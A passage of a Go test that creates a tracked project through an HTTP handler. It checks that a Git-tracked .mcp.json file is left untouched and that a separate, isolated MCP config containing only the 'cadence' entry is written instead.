		`{"key":"TRK","name":"Tracked MCP","root_dir":`+strconv.Quote(trackedRepo)+`}`,
	))
	createTracked.Header.Set("Content-Type", "application/json")
	createTrackedRec := httptest.NewRecorder()
	srv.ServeHTTP(createTrackedRec, createTracked)
	if createTrackedRec.Code != http.StatusCreated {
		t.Fatalf("POST tracked project failed: %d %s", createTrackedRec.Code, createTrackedRec.Body.String())
	}
	gotTracked, _ := os.ReadFile(filepath.Join(trackedRepo, ".mcp.json"))
	if string(gotTracked) != origTracked {
		t.Fatalf("expected Git-tracked .mcp.json untouched, got: %s", string(gotTracked))
	}
	isoPath := filepath.Join(filepath.Dir(toolsDir), "mcp", "TRK.mcp.json")
	isoRaw, err := os.ReadFile(isoPath)
	if err != nil || !strings.Contains(string(isoRaw), `"cadence"`) || strings.Contains(string(isoRaw), `"shepherd"`) {
		t.Fatalf("expected isolated Cadence-only MCP config at %s, got %s err=%v", isoPath, string(isoRaw), err)
	}
}
